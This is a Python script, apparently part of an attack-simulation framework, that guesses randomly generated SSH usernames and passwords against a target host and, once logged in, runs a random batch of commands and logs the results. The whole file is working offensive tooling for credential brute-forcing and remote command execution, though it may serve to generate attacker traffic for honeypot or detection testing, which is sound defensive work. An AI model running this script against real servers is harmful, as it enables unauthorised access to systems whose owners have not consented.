#!/usr/bin/env python3
"""SSH discovery — brute-force auth attempts followed by command execution."""

import sys, os, time
sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..'))

from core import cli, config as cfg
from core.client import SSHClient
from core.logging import AttackerLog
from core.randomizer import username, password, commands, delay


def run(target, port, config, log, verbose=False):
    ssh_cfg = config.get('ssh', {})
    auth_retries = ssh_cfg.get('auth_retries', 2)
    min_cmds = ssh_cfg.get('min_commands', 3)
    max_cmds = ssh_cfg.get('max_commands', 8)

    if verbose:
        print(f"[*] Phase 1: SSH auth attempts on {target}:{port}")

    client = SSHClient(target, port, config.get('timeout', 10))
    ok, msg = False, ""
    for attempt in range(auth_retries):
        user = username()
        pwd = password()
        ok, msg = client.connect(user, pwd)
        log.write(f"ssh_auth username={user} password={pwd} success={ok} detail={msg}")
        if verbose:
            print(f"    {user}:{pwd} -> {'SUCCESS' if ok else 'FAILED'}")
        if ok:
            break
        if attempt < auth_retries - 1:
            time.sleep(delay(1.0, 3.0))

    if not ok:
        if verbose:
            print("[!] All auth attempts failed.")
        client.close()
        return

    if verbose:
        print(f"[*] Phase 2: Executing commands on {target}")
    cmd_list = commands(min_cmds, max_cmds)
    for i, cmd in enumerate(cmd_list):
        time.sleep(delay(0.5, 2.0))
        ok, output = client.exec(cmd)
        log.command(cmd, output)
        if verbose:
            preview = output[:100].replace('\n', '\\n') if output else '(no output)'
            print(f"    [{i+1}/{len(cmd_list)}] {cmd} -> {preview}")

    client.close()
    if verbose:
        print("[+] SSH discovery complete")


def main():
    ns = cli.parse_args("SSH discovery — brute-force auth and command execution")
    c = cfg.load('ssh_discovery')
    log = AttackerLog('ssh_discovery', verbose=ns.verbose)
    if ns.verbose:
        print(f"[*] Target: {ns.target}:{ns.ssh_port}")
    run(ns.target, ns.ssh_port, c, log, verbose=ns.verbose)


if __name__ == '__main__':
    main()
